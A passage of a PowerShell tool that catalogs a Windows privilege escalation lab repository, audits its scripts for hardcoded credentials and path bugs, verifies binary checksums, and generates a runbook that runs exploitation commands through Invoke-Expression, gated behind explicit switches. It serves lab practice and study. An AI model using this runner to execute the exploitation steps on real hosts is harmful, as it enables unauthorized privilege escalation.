            description = 'Pictures/Dll-Hijacking-Manual-Setup*.png exist, but there is no Notes/DllHijacking.md and no lab setup script. This is a documentation gap, not a verified procedure.'
            setupScript = ''
            fixedScript = ''
            setup = @()
            enumeration = @()
            exploitation = @()
            mitigation = 'Manual review required; do not treat image-only screenshots as a complete procedure.'
            references = @()
            noteCodeBlocks = @()
            sourceRoot = $Root
            resources = $dllImages
        })
    }

    return @($techniques)
}

function Get-FileRecords {
    param([string]$Root)

    $excludeDirs = @('(^|[\\/])\.git([\\/]|$)')
    $files = Get-ChildItem -LiteralPath $Root -Recurse -File -Force -ErrorAction SilentlyContinue |
        Where-Object {
            $rel = $_.FullName.Substring($Root.Length).TrimStart('\', '/')
            $skip = $false
            foreach ($re in $excludeDirs) { if ($rel -match $re) { $skip = $true; break } }
            # Skip compatibility alias directories when the canonical directory exists.
            if (-not $skip) {
                if (($rel -like 'Lab-Setup-Scripts/*' -and (Test-Path -LiteralPath (Join-Path $Root 'Scripts'))) -or
                    ($rel -like 'Lab-Setup-Source-Code/*' -and (Test-Path -LiteralPath (Join-Path $Root 'Source'))) -or
                    ($rel -like 'Lab-Setup-Binary/*' -and (Test-Path -LiteralPath (Join-Path $Root 'Binaries')))) {
                    $skip = $true
                }
            }
            return -not $skip
        }

    $records = New-Object System.Collections.ArrayList
    foreach ($f in $files) {
        $rel = $f.FullName.Substring($Root.Length).TrimStart('\', '/')
        $ext = $f.Extension.ToLowerInvariant()
        $kind = 'other'
        if ($rel -like 'Notes/*' -and $ext -eq '.md') { $kind = 'note' }
        elseif ($rel -like 'Lab-Setup-Scripts/*' -and $ext -eq '.ps1') { $kind = 'setup-script' }
        elseif ($rel -like 'Lab-Setup-Source-Code/*') { $kind = 'source' }
        elseif ($rel -like 'Lab-Setup-Binary/*') { $kind = 'binary' }
        elseif ($rel -like 'Pictures/*') { $kind = 'image' }
        elseif ($ext -eq '.ps1') { $kind = 'script' }
        elseif ($ext -eq '.json') { $kind = 'json' }
        elseif ($ext -eq '.md') { $kind = 'docs' }

        $rec = [pscustomobject]@{
            path = $rel
            kind = $kind
            bytes = [int64]$f.Length
            md5 = (Get-FileHash -LiteralPath $f.FullName -Algorithm MD5).Hash.ToLowerInvariant()
            sha256 = (Get-FileHash -LiteralPath $f.FullName -Algorithm SHA256).Hash.ToLowerInvariant()
            linkedBy = (New-Object System.Collections.ArrayList)
            checksumExpected = ''
            checksumMatches = $null
            issue = ''
        }
        [void]$records.Add($rec)
    }
    return @($records)
}

function Link-Resources {
    param(
        [string]$Root,
        $Records,
        $Techniques
    )

    $linksByNote = @{}
    foreach ($t in $Techniques) {
        if (-not $t.note) { continue }
        $path = Join-Path $Root $t.note
        if (-not (Test-Path -LiteralPath $path)) { continue }
        $text = Get-Content -LiteralPath $path -Raw
        foreach ($u in (Get-MarkdownLinks -Text $text)) {
            if ($u -like '/Lab-Setup-Scripts/*' -or $u -like '/Lab-Setup-Source-Code/*' -or $u -like '/Lab-Setup-Binary/*' -or $u -like '/Pictures/*') {
                $rel = $u.TrimStart('/')
                foreach ($r in $Records) {
                    if ($r.path -eq $rel -and ($r.linkedBy -notcontains $t.note)) {
                        [void]$r.linkedBy.Add($t.note)
                    }
                }
            }
        }
    }
    return $Records
}

function Get-Issues {
    param(
        [string]$Root,
        $Techniques,
        $Records
    )

    $issues = New-Object System.Collections.ArrayList
    $issueIds = New-Object System.Collections.ArrayList

    function Add-Issue {
        param([string]$Id, [string]$Severity, [string]$File, [string]$Detail, [string]$Fix)
        if ($issueIds -contains $Id) { return }
        [void]$issueIds.Add($Id)
        [void]$issues.Add([pscustomobject]@{
            id = $Id
            severity = $Severity
            file = $File
            detail = $Detail
            fix = $Fix
        })
    }

    # Hardcoded credential in the Runas lab script (not a placeholder).
    $runas = Join-Path $Root 'Lab-Setup-Scripts/StoredCredentialsRunas.ps1'
    if (Test-Path -LiteralPath $runas) {
        $text = Get-Content -LiteralPath $runas -Raw
        if ($text -match '-Password\s+\S+') {
            Add-Issue 'storedcredentialsrunas-hardcoded' 'Medium' 'Lab-Setup-Scripts/StoredCredentialsRunas.ps1' `
                'The script hardcodes the stored-credential password instead of prompting for it.' `
                'Use fixed/StoredCredentialsRunas.ps1, which accepts/prompts for a SecureString.'
        }
    }

    # Unquoted service path mkdir bug.
    $unq = Join-Path $Root 'Lab-Setup-Scripts/UnquotedServicePath.ps1'
    if (Test-Path -LiteralPath $unq) {
        $text = Get-Content -LiteralPath $unq -Raw
        if ($text -match 'mkdir C:\\Program` Files') {
            $fixedUnq = Join-Path $Root 'fixed/UnquotedServicePath.ps1'
            $severity = 'High'
            $fix = 'Use fixed/UnquotedServicePath.ps1, which uses New-Item -Path $folderPath -ItemType Directory -Force.'
            if (Test-Path -LiteralPath $fixedUnq) { $severity = 'Low' }
            Add-Issue 'unquoted-service-path-mkdir' $severity 'Lab-Setup-Scripts/UnquotedServicePath.ps1' `
                'The first-run mkdir command is unquoted and can create unintended paths.' `
                $fix
        }
    }

    # Hardcoded lab credentials.
    foreach ($pair in @(
        @('Lab-Setup-Scripts/EnableLocalAdmin.ps1', 'Hardcoded Administrator password'),
        @('Lab-Setup-Scripts/StoredCredentialsWinlogon.ps1', 'Hardcoded Administrator/auto-logon password'),
        @('Lab-Setup-Source-Code/CustomDotNetApp.cs', 'Hardcoded application credential'),
        @('Lab-Setup-Source-Code/CustomJavaApp.java', 'Hardcoded application credential')
    )) {
        $p = Join-Path $Root $pair[0]
        if (Test-Path -LiteralPath $p) {
            Add-Issue ('hardcoded-' + ($pair[0] -replace '[^a-z0-9]+', '-')) 'Medium' $pair[0] $pair[1] `
                'Use a lab-only override or fixed/EnableLocalAdmin.ps1 / fixed/StoredCredentialsWinlogon.ps1; never reuse outside the lab.'
        }
    }

    # Source typo in CustomDotNetApp.
    $cdna = Join-Path $Root 'Lab-Setup-Source-Code/CustomDotNetApp.cs'
    if (Test-Path -LiteralPath $cdna) {
        $text = Get-Content -LiteralPath $cdna -Raw
        if ($text -match 'Adminstrator') {
            Add-Issue 'customdotnetapp-typo' 'Low' 'Lab-Setup-Source-Code/CustomDotNetApp.cs' `
                'The hardcoded username is misspelled "Adminstrator"; the compiled binary expects the same typo.' `
                'Correct both the variable and comparison if rebuilding; otherwise document the lab credential exactly.'
        }
    }

    # Installer metadata vs setup script service name/display mismatch.
    $inst = Join-Path $Root 'Lab-Setup-Source-Code/ProjectInstaller.CustomDotNetApp.Designer.cs'
    if (Test-Path -LiteralPath $inst) {
        $text = Get-Content -LiteralPath $inst -Raw
        if ($text -match 'ServiceName = "Service5"' -and $text -match 'DisplayName = "\.NET Custom Service"') {
            Add-Issue 'customdotnetapp-installer-mismatch' 'Medium' 'Lab-Setup-Source-Code/ProjectInstaller.CustomDotNetApp.Designer.cs' `
                'The installer metadata uses Service5/.NET Custom Service, while the setup script installs Custom Dot Net Service / Custom .NET Service.' `
                'Use one identity consistently (New-Service or the installer) and document it.'
        }
    }

    # Missing build/project files.
    $missingBuild = @(
        'Lab-Setup-Source-Code/*.csproj',
        'Lab-Setup-Source-Code/*.sln',
        'Lab-Setup-Source-Code/ProjectInstaller.cs',
        'Lab-Setup-Source-Code/*Designer.cs'  # service designer files, not just ProjectInstaller
    )
    $hasCsproj = Get-ChildItem -LiteralPath (Join-Path $Root 'Lab-Setup-Source-Code') -Filter *.csproj -ErrorAction SilentlyContinue
    $hasSln = Get-ChildItem -LiteralPath (Join-Path $Root 'Lab-Setup-Source-Code') -Filter *.sln -ErrorAction SilentlyContinue
    $hasProjectInstaller = Get-ChildItem -LiteralPath (Join-Path $Root 'Lab-Setup-Source-Code') -Filter 'ProjectInstaller.cs' -ErrorAction SilentlyContinue
    $hasServiceDesigner = Get-ChildItem -LiteralPath (Join-Path $Root 'Lab-Setup-Source-Code') -Filter '*Designer.cs' -ErrorAction SilentlyContinue |
        Where-Object { $_.Name -notlike 'ProjectInstaller.*' }
    if (-not $hasCsproj -or -not $hasSln -or -not $hasProjectInstaller -or -not $hasServiceDesigner) {
        Add-Issue 'missing-build-resources' 'Medium' 'Lab-Setup-Source-Code/' `
            'The source tree has no .csproj/.sln, ProjectInstaller.cs, or service designer files, so the provided source cannot be rebuilt as-is.' `
            'Use Cookbook/Build (generated csproj/Program.cs/designer files) or rebuild in Visual Studio with the missing project items added.'
    }

    # Unreferenced scripts (documentation gaps).
    $linked = New-Object System.Collections.ArrayList
    foreach ($t in $Techniques) {
        if ($t.setupScript) { [void]$linked.Add($t.setupScript) }
        if ($t.PSObject.Properties['fixedScript']) { [void]$linked.Add($t.fixedScript) }
    }
    # Helper scripts referenced by notes/README but not represented as a technique's setupScript.
    foreach ($helper in @(
        'Lab-Setup-Scripts/EnableLocalAdmin.ps1',
        'Lab-Setup-Scripts/EnableUAC.ps1',
        'Lab-Setup-Scripts/TurnOffAV.ps1',
        'Lab-Setup-Scripts/HardcodedCredentialsJavaApp.ps1'
    )) {
        if ($linked -notcontains $helper) { [void]$linked.Add($helper) }
    }
    foreach ($s in (Get-ChildItem -LiteralPath (Join-Path $Root 'Lab-Setup-Scripts') -Filter *.ps1 -ErrorAction SilentlyContinue)) {
        $rel = 'Lab-Setup-Scripts/' + $s.Name
        if ($linked -notcontains $rel) {
            Add-Issue ('unreferenced-script-' + $s.Name.ToLowerInvariant()) 'Low' $rel `
                'The script is not referenced by a technique note or the README.' `
                'Add a note/technique entry or document it as a helper; StoredCredentialsWinlogon.ps1 is the main example.'
        }
    }

    # Image-only / unlinked images.
    $imageRecords = @($Records | Where-Object { $_.kind -eq 'image' })
    $unlinkedImages = @($imageRecords | Where-Object { $_.linkedBy.Count -eq 0 })
    if ($unlinkedImages.Count -gt 0) {
        Add-Issue 'unlinked-images' 'Low' 'Pictures/*' `
            "$($unlinkedImages.Count) image file(s) are not referenced by any note." `
            'Link them to the relevant note or document them as assets; Dll-Hijacking images are a known example.'
    }

    $dllNote = Join-Path $Root 'Notes/DllHijacking.md'
    if (-not (Test-Path -LiteralPath $dllNote)) {
        Add-Issue 'dll-hijacking-note-missing' 'Medium' 'Notes/DllHijacking.md' `
            'Dll-Hijacking screenshots exist but there is no note or lab setup script.' `
            'Create a note with commands, prerequisites, and verification, or remove the orphan images.'
    }

    return @($issues)
}

function Write-Report {
    param(
        [string]$OutDir,
        $Techniques,
        $Records,
        $Issues
    )

    $playbookJson = Join-Path $OutDir 'cookbook-playbooks.json'
    $resourcesJson = Join-Path $OutDir 'cookbook-resources.json'
    $runbook = Join-Path $OutDir 'cookbook-runbook.ps1'

    $docCount = @($Techniques | Where-Object { $_.documented }).Count
    $scriptCount = @($Techniques | Where-Object { $_.setupScript }).Count
    $binaryCount = @($Records | Where-Object { $_.kind -eq 'binary' }).Count
    $imageCount = @($Records | Where-Object { $_.kind -eq 'image' }).Count
    $highIssues = @($Issues | Where-Object { $_.severity -in @('High', 'Medium') })

    $lines = New-Object System.Collections.ArrayList
    [void]$lines.Add('# Windows Local Privilege Escalation Cookbook — Integration Report')
    [void]$lines.Add('')
    [void]$lines.Add("- Source: https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook")
    [void]$lines.Add("- Techniques: $($Techniques.Count) ($docCount documented, $($Techniques.Count - $docCount) additional/image-only)")
    [void]$lines.Add("- Setup scripts referenced by techniques: $scriptCount")
    [void]$lines.Add("- Binary assets: $binaryCount; image assets: $imageCount")
    [void]$lines.Add("- Issues: $($Issues.Count) total, $($highIssues.Count) High/Medium")
    [void]$lines.Add('')
    [void]$lines.Add('## Technique summary')
    [void]$lines.Add('')
    [void]$lines.Add('| ID | Name | Category | Severity | Documented | Setup script |')
    [void]$lines.Add('|---|---|---|---|---|---|')
    foreach ($t in $Techniques) {
        [void]$lines.Add("| $($t.id) | $($t.name) | $($t.category) | $($t.severity) | $($t.documented) | $($t.setupScript) |")
    }
    [void]$lines.Add('')
    [void]$lines.Add('## Issues / missing resources')
    [void]$lines.Add('')
    if ($Issues.Count -eq 0) {
        [void]$lines.Add('No issues detected.')
    }
    else {
        [void]$lines.Add('| ID | Severity | File | Detail | Fix |')
        [void]$lines.Add('|---|---|---|---|---|')
        foreach ($i in $Issues) {
            [void]$lines.Add("| $($i.id) | $($i.severity) | $($i.file) | $($i.detail) | $($i.fix) |")
        }
    }
    [void]$lines.Add('')
    [void]$lines.Add('## Checksums')
    [void]$lines.Add('')
    $checksums = Get-ChecksumRecords -Path (Join-Path $Root 'Lab-Setup-Binary/Checksum-Binaries.txt')
    foreach ($c in $checksums) {
        $rec = $Records | Where-Object { $_.path -eq ('Lab-Setup-Binary/' + $c.file) } | Select-Object -First 1
        if ($rec) {
            $ok = if ($rec.md5 -eq $c.md5) { 'OK' } else { 'MISMATCH' }
            [void]$lines.Add("- $($c.file): $ok (expected $($c.md5), actual $($rec.md5))")
        }
        else {
            [void]$lines.Add("- $($c.file): MISSING")
        }
    }
    [void]$lines.Add('')
    [void]$lines.Add('## Generated artifacts')
    [void]$lines.Add('')
    [void]$lines.Add("- `$playbookJson` — technique metadata, setup/enumeration/exploitation commands, references")
    [void]$lines.Add("- `$resourcesJson` — file inventory, hashes, links, checksums, issues")
    [void]$lines.Add("- `$runbook` — safe PowerShell runbook (dry-run by default)")
    [void]$lines.Add('- `fixed/` — corrected copies of broken/hardcoded lab scripts')
    [void]$lines.Add('')
    [void]$lines.Add('## Safety')
    [void]$lines.Add('')
    [void]$lines.Add('These are lab-only Windows privilege-escalation techniques. Run only in a lab you own or are authorized to test. The generated runbook is dry-run by default; setup scripts that restart the host are skipped unless `-AllowRestart`, and exploitation commands require `-Exploit` in addition to `-Execute -Yes`.')
    [void]$lines.Add('')

    Set-Content -LiteralPath (Join-Path $OutDir 'Cookbook-Report.md') -Value ($lines -join "`n") -Encoding UTF8
}

function New-Runbook {
    param([string]$OutDir, $Techniques)

    $path = Join-Path $OutDir 'cookbook-runbook.ps1'
    $content = @'
<#
.SYNOPSIS
    Generated Cookbook runbook (safe by default).

.DESCRIPTION
    Dry-run unless -Execute -Yes. Setup scripts that restart the computer are
    skipped unless -AllowRestart. Exploitation commands require -Exploit.

.EXAMPLE
    .\cookbook-runbook.ps1

.EXAMPLE
    .\cookbook-runbook.ps1 -Execute -Yes -AllowRestart

.EXAMPLE
    .\cookbook-runbook.ps1 -Execute -Yes -Exploit
#>
[CmdletBinding()]
param(
    [switch]$Execute,
    [switch]$Yes,
    [switch]$AllowRestart,
    [switch]$Exploit
)

$ErrorActionPreference = 'Stop'
$Playbooks = Join-Path $PSScriptRoot 'cookbook-playbooks.json'
if (-not (Test-Path -LiteralPath $Playbooks)) { throw "Missing $Playbooks" }
$data = Get-Content -LiteralPath $Playbooks -Raw | ConvertFrom-Json

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object Security.Principal.WindowsPrincipal($id)
    return $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Write-Section {
    param([string]$Text)
    Write-Host ''
    Write-Host ('=' * 78) -ForegroundColor Cyan
    Write-Host $Text -ForegroundColor Cyan
    Write-Host ('=' * 78) -ForegroundColor Cyan
}

function Invoke-Commands {
    param([string[]]$Commands, [string]$Label)
    if (-not $Commands -or $Commands.Count -eq 0) { return }
    Write-Host "[+] $Label" -ForegroundColor Green
    foreach ($cmd in $Commands) {
        if ($Execute -and $Yes) {
            Write-Host "    >>> $cmd" -ForegroundColor Yellow
            try {
                Invoke-Expression $cmd
            }
            catch {
                Write-Host "    [!] failed: $($_.Exception.Message)" -ForegroundColor Red
            }
        }
        else {
            Write-Host "    MANUAL: $cmd" -ForegroundColor DarkGray
        }
    }
}

function Invoke-SetupScript {
    param([string]$ScriptPath, [string]$FixedPath)
    $path = $ScriptPath
    if ($FixedPath -and (Test-Path -LiteralPath (Join-Path $PSScriptRoot $FixedPath))) {
        $path = $FixedPath
    }
    if (-not $path) { return }
    if (-not (Test-Path -LiteralPath (Join-Path $PSScriptRoot $path))) {
        Write-Host "    [!] missing setup script: $path" -ForegroundColor Red
        return
    }
    $full = Join-Path $PSScriptRoot $path
    $restarts = Select-String -LiteralPath $full -Pattern 'Restart-Computer' -SimpleMatch -ErrorAction SilentlyContinue
    if ($restarts -and -not $AllowRestart) {
        Write-Host "    [SKIP] $path restarts the computer; use -AllowRestart" -ForegroundColor Yellow
        return
    }
    if ($Execute -and $Yes) {
        Write-Host "    >>> executing $path" -ForegroundColor Yellow
        try {
            & $full
        }
        catch {
            Write-Host "    [!] setup failed: $($_.Exception.Message)" -ForegroundColor Red
        }
    }
    else {
        Write-Host "    MANUAL: run $path" -ForegroundColor DarkGray
    }
}

Write-Section 'Windows Local Privilege Escalation Cookbook — generated runbook'
if (-not (Test-Admin)) {
    Write-Host '[!] This runbook should be run from an elevated PowerShell for setup steps.' -ForegroundColor Yellow
}
Write-Host "    Execute: $Execute  Yes: $Yes  AllowRestart: $AllowRestart  Exploit: $Exploit" -ForegroundColor DarkGray

foreach ($t in @($data.techniques)) {
    Write-Section $t.name
    Write-Host "    Category: $($t.category) | Severity: $($t.severity) | Documented: $($t.documented)" -ForegroundColor DarkGray
    if (-not $t.documented) {
        Write-Host '    [!] Incomplete/image-only entry; manual review required.' -ForegroundColor Yellow
    }

    if ($t.setupScript) {
        Invoke-SetupScript -ScriptPath $t.setupScript -FixedPath (Get-PropValue $t 'fixedScript' '')
    }
    Invoke-Commands -Commands $t.setup -Label 'Setup steps'
    Invoke-Commands -Commands $t.enumeration -Label 'Enumeration'
    if ($Exploit -and $Execute -and $Yes) {
        Invoke-Commands -Commands $t.exploitation -Label 'Exploitation (EXPLICIT)'
    }
    else {
        Write-Host '[+] Exploitation commands (run manually only with authorization):' -ForegroundColor Green
        foreach ($cmd in @($t.exploitation)) {
            Write-Host "    MANUAL: $cmd" -ForegroundColor DarkGray
        }
    }
    Write-Host "[+] Mitigation: $($t.mitigation)" -ForegroundColor DarkGray
}

Write-Section 'Done'
'@
    Set-Content -LiteralPath $path -Value $content -Encoding UTF8
}

function Invoke-CookbookRun {
    param([string]$OutDir, [switch]$Execute, [switch]$Yes, [switch]$AllowRestart, [switch]$Exploit)
    $runbook = Join-Path $OutDir 'cookbook-runbook.ps1'
    if (-not (Test-Path -LiteralPath $runbook)) { throw "Runbook not found: $runbook" }
    & $runbook -Execute:$Execute -Yes:$Yes -AllowRestart:$AllowRestart -Exploit:$Exploit
}

function Show-Techniques {
    param($Techniques, [string]$Filter)
    $items = @($Techniques)
    if ($Filter) { $items = @($items | Where-Object { $_.id -match $Filter -or $_.name -match $Filter }) }
    $rows = @($items | ForEach-Object {
        [pscustomobject]@{
            Id = $_.id
            Name = $_.name
            Severity = $_.severity
            Documented = $_.documented
            Setup = $_.setupScript
            Fixed = (Get-PropValue $_ 'fixedScript' '')
        }
    })
    $rows | Format-Table -AutoSize | Out-String -Width 4096 | Write-Host
    Write-Host ("{0} technique(s)." -f $rows.Count)
}

function Show-Resources {
    param($Records, $Issues, [string]$Filter)
    $items = @($Records)
    if ($Filter) { $items = @($items | Where-Object { $_.path -match $Filter }) }
    $rows = @($items | ForEach-Object {
        [pscustomobject]@{
            Path = $_.path
            Kind = $_.kind
            Bytes = $_.bytes
            MD5 = $_.md5
            Links = $_.linkedBy.Count
            Issue = $_.issue
        }
    })
    $rows | Format-Table -AutoSize | Out-String -Width 4096 | Write-Host
    Write-Host ("{0} file(s); {1} issue(s)." -f $rows.Count, $Issues.Count)
}

function Test-Cookbook {
    param([string]$Root, [string]$OutDir, [switch]$Strict, [switch]$AllowUnpinnedHash)

    $structuralProblems = New-Object System.Collections.ArrayList
    $auditProblems = New-Object System.Collections.ArrayList

    $readme = Join-Path $Root 'README.md'
    if (-not (Test-Path -LiteralPath $readme)) { [void]$structuralProblems.Add('README.md missing') }

    $notes = Get-ChildItem -LiteralPath (Join-Path $Root 'Notes') -Filter *.md -ErrorAction SilentlyContinue
    if (-not $notes -or $notes.Count -eq 0) { [void]$structuralProblems.Add('No Notes/*.md files') }

    $scripts = Get-ChildItem -LiteralPath (Join-Path $Root 'Lab-Setup-Scripts') -Filter *.ps1 -ErrorAction SilentlyContinue
    foreach ($s in $scripts) {
        $errs = $null
        [void][System.Management.Automation.Language.Parser]::ParseFile($s.FullName, [ref]$null, [ref]$errs)
        if ($errs -and $errs.Count -gt 0) {
            [void]$structuralProblems.Add("Syntax error: $($s.Name): $($errs[0].Message)")
        }
    }

    foreach ($fixed in (Get-ChildItem -LiteralPath (Join-Path $PSScriptRoot 'fixed') -Filter *.ps1 -ErrorAction SilentlyContinue)) {
        $errs = $null
        [void][System.Management.Automation.Language.Parser]::ParseFile($fixed.FullName, [ref]$null, [ref]$errs)
        if ($errs -and $errs.Count -gt 0) {
            [void]$structuralProblems.Add("Syntax error in fixed/$($fixed.Name): $($errs[0].Message)")
        }
    }

    # Load SHA-256 manifest if present
    $shaManifestPath = Join-Path $Root 'checksums.sha256.json'
    $expectedSha256 = @{}
    if (Test-Path -LiteralPath $shaManifestPath) {
        try { 
            $json = Get-Content -LiteralPath $shaManifestPath -Raw | ConvertFrom-Json -AsHashtable
            if ($json -is [hashtable]) { $expectedSha256 = $json }
            else { $expectedSha256 = @{}; foreach ($prop in $json.PSObject.Properties) { $expectedSha256[$prop.Name] = $prop.Value } }
        } catch { $err = $_; Write-Warning "Failed to parse ${shaManifestPath}: $($err.Exception.Message)" }
    }
    # Load MD5 manifest
    $md5ManifestPath = Join-Path $Root 'Lab-Setup-Binary/Checksum-Binaries.txt'
    $expectedMd5 = @{}
    $md5Records = @()
    if (Test-Path -LiteralPath $md5ManifestPath) {
        $md5Records = Get-ChecksumRecords -Path $md5ManifestPath
        foreach ($r in $md5Records) { $expectedMd5[$r.file] = $r.md5 }
    }

    # Combine unique files from both manifests
    $allFiles = @($md5Records.file) + @($expectedSha256.Keys | Where-Object { $expectedMd5.ContainsKey($_) -eq $false })
    $allFiles = $allFiles | Select-Object -Unique

    foreach ($file in $allFiles) {
        $p = Join-Path $Root ('Lab-Setup-Binary/' + $file)
        if (-not (Test-Path -LiteralPath $p)) {
            [void]$structuralProblems.Add("Missing binary: $file")
            continue
        }
        try {
            $result = Resolve-BinaryChecksum -FilePath $p -ExpectedSha256 $expectedSha256 -ExpectedMd5 $expectedMd5 -Strict:$Strict -AllowUnpinnedHash:$AllowUnpinnedHash
        } catch {
            [void]$structuralProblems.Add($_.Exception.Message)
        }
    }

    $playbooks = Join-Path $OutDir 'cookbook-playbooks.json'
    $resources = Join-Path $OutDir 'cookbook-resources.json'
    foreach ($p in @($playbooks, $resources)) {
        if (-not (Test-Path -LiteralPath $p)) { [void]$structuralProblems.Add("Missing generated JSON: $(Split-Path -Leaf $p)"); continue }
        try { $null = Get-Content -LiteralPath $p -Raw | ConvertFrom-Json }
        catch { [void]$structuralProblems.Add("Invalid JSON: $(Split-Path -Leaf $p)") }
    }

    $runbook = Join-Path $OutDir 'cookbook-runbook.ps1'
    if (-not (Test-Path -LiteralPath $runbook)) { [void]$structuralProblems.Add('Missing cookbook-runbook.ps1') }
    else {
        $errs = $null
        [void][System.Management.Automation.Language.Parser]::ParseFile($runbook, [ref]$null, [ref]$errs)
        if ($errs -and $errs.Count -gt 0) { [void]$structuralProblems.Add("Syntax error in cookbook-runbook.ps1: $($errs[0].Message)") }
    }

    $issues = Get-Issues -Root $Root -Techniques (Get-Techniques -Root $Root) -Records (Get-FileRecords -Root $Root)
    foreach ($i in $issues) {
        if ($i.severity -eq 'High') { [void]$auditProblems.Add("High issue: $($i.id) — $($i.detail)") }
    }

    Write-Host ''
    Write-Host 'Cookbook verification' -ForegroundColor Cyan
    $allProblems = @($structuralProblems) + @($auditProblems)
    if ($allProblems.Count -eq 0) {
        Write-Host '  OK: checksums, PowerShell syntax, generated JSON, runbook, and audit issues.' -ForegroundColor Green
    }
    else {
        if ($structuralProblems.Count -gt 0) {
            Write-Host '  Structural problems:' -ForegroundColor Red
            foreach ($p in $structuralProblems) { Write-Host "  [!] $p" -ForegroundColor Red }
        }
        if ($auditProblems.Count -gt 0) {
            Write-Host '  Audit findings (informational):' -ForegroundColor Yellow
            foreach ($p in $auditProblems) { Write-Host "  [*] $p" -ForegroundColor Yellow }
        }
    }
    if ($Strict -and $structuralProblems.Count -gt 0) { return 1 }
    return 0
}

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
$root = Resolve-CookbookRoot -Suggested $Root
$out = Resolve-OutDir -Suggested $Out
$techniques = Get-Techniques -Root $root
$records = Get-FileRecords -Root $root
$records = Link-Resources -Root $root -Records $records -Techniques $techniques
$issues = Get-Issues -Root $root -Techniques $techniques -Records $records

switch ($Action) {
    'import' {
        $playbooks = [pscustomobject]@{
            source = 'https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook'
            root = $root
            imported = (Get-Date).ToString('o')
            counts = [pscustomobject]@{
                techniques = $techniques.Count
                documented = @($techniques | Where-Object { $_.documented }).Count
                setupScripts = @($techniques | Where-Object { $_.setupScript }).Count
                files = $records.Count
                images = @($records | Where-Object { $_.kind -eq 'image' }).Count
                binaries = @($records | Where-Object { $_.kind -eq 'binary' }).Count
                issues = $issues.Count
            }
            techniques = @($techniques)
        }
        Set-Content -LiteralPath (Join-Path $out 'cookbook-playbooks.json') -Value (ConvertTo-Json -InputObject $playbooks -Depth 20) -Encoding UTF8

        $resources = [pscustomobject]@{
            source = 'https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook'
            root = $root
            imported = (Get-Date).ToString('o')
            counts = [pscustomobject]@{
                files = $records.Count
                notes = @($records | Where-Object { $_.kind -eq 'note' }).Count
                setupScripts = @($records | Where-Object { $_.kind -eq 'setup-script' }).Count
                sourceFiles = @($records | Where-Object { $_.kind -eq 'source' }).Count
                binaries = @($records | Where-Object { $_.kind -eq 'binary' }).Count
                images = @($records | Where-Object { $_.kind -eq 'image' }).Count
                issues = $issues.Count
            }
            checksums = Get-ChecksumRecords -Path (Join-Path $root 'Lab-Setup-Binary/Checksum-Binaries.txt')
            files = @($records)
            issues = @($issues)
        }
        Set-Content -LiteralPath (Join-Path $out 'cookbook-resources.json') -Value (ConvertTo-Json -InputObject $resources -Depth 20) -Encoding UTF8

        $lines = New-Object System.Collections.ArrayList
        [void]$lines.Add('# Cookbook Techniques')
        [void]$lines.Add('')
        [void]$lines.Add('| ID | Name | Category | Severity | Documented | Setup script | Fixed script |')
        [void]$lines.Add('|---|---|---|---|---|---|---|')
        foreach ($t in $techniques) {
            [void]$lines.Add("| $($t.id) | $($t.name) | $($t.category) | $($t.severity) | $($t.documented) | $($t.setupScript) | $((Get-PropValue $t 'fixedScript' '')) |")
        }
        [void]$lines.Add('')
        [void]$lines.Add('## Issues')
        [void]$lines.Add('')
        if ($issues.Count -eq 0) { [void]$lines.Add('None.') }
        else {
            [void]$lines.Add('| ID | Severity | File | Detail | Fix |')
            [void]$lines.Add('|---|---|---|---|---|')
            foreach ($i in $issues) {
                [void]$lines.Add("| $($i.id) | $($i.severity) | $($i.file) | $($i.detail) | $($i.fix) |")
            }
        }
        Set-Content -LiteralPath (Join-Path $out 'cookbook-playbooks.md') -Value ($lines -join "`n") -Encoding UTF8

        $lines = New-Object System.Collections.ArrayList
        [void]$lines.Add('# Cookbook Resources')
        [void]$lines.Add('')
        [void]$lines.Add("Files: $($records.Count); images: $(@($records | Where-Object { $_.kind -eq 'image' }).Count); binaries: $(@($records | Where-Object { $_.kind -eq 'binary' }).Count); issues: $($issues.Count)")
        [void]$lines.Add('')
        [void]$lines.Add('| Path | Kind | Bytes | MD5 | Links | Issue |')
        [void]$lines.Add('|---|---|---:|---|---:|---|')
        foreach ($r in $records) {
            [void]$lines.Add("| $($r.path) | $($r.kind) | $($r.bytes) | $($r.md5) | $($r.linkedBy.Count) | $($r.issue) |")
        }
        [void]$lines.Add('')
        [void]$lines.Add('## Issues')
        [void]$lines.Add('')
        if ($issues.Count -eq 0) { [void]$lines.Add('None.') }
        else {
            [void]$lines.Add('| ID | Severity | File | Detail | Fix |')
            [void]$lines.Add('|---|---|---|---|---|')
            foreach ($i in $issues) {
                [void]$lines.Add("| $($i.id) | $($i.severity) | $($i.file) | $($i.detail) | $($i.fix) |")
            }
        }
        Set-Content -LiteralPath (Join-Path $out 'cookbook-resources.md') -Value ($lines -join "`n") -Encoding UTF8

        New-Runbook -OutDir $out -Techniques $techniques
        Write-Report -OutDir $out -Techniques $techniques -Records $records -Issues $issues

        Write-Host ''
        Write-Host 'Cookbook import complete' -ForegroundColor Green
        Write-Host "  Root:  $root"
        Write-Host "  Out:   $out"
        Write-Host ("  Techniques: {0} ({1} documented)" -f $techniques.Count, @($techniques | Where-Object { $_.documented }).Count)
        Write-Host ("  Files: {0}; issues: {1}" -f $records.Count, $issues.Count)
        Write-Host '  Artifacts: cookbook-playbooks.json/.md, cookbook-resources.json/.md, cookbook-runbook.ps1, Cookbook-Report.md'
    }
    'list' {
        Show-Techniques -Techniques $techniques -Filter $Filter
    }
    'resources' {
        Show-Resources -Records $records -Issues $issues -Filter $Filter
    }
    'verify' {
        $code = Test-Cookbook -Root $root -OutDir $out -Strict:$Strict
        exit $code
    }
    'plan' {
        New-Runbook -OutDir $out -Techniques $techniques
        Write-Host "Runbook -> $(Join-Path $out 'cookbook-runbook.ps1')"
    }
    'run' {
        Invoke-CookbookRun -OutDir $out -Execute:$Execute -Yes:$Yes -AllowRestart:$AllowRestart -Exploit:$Exploit
    }
}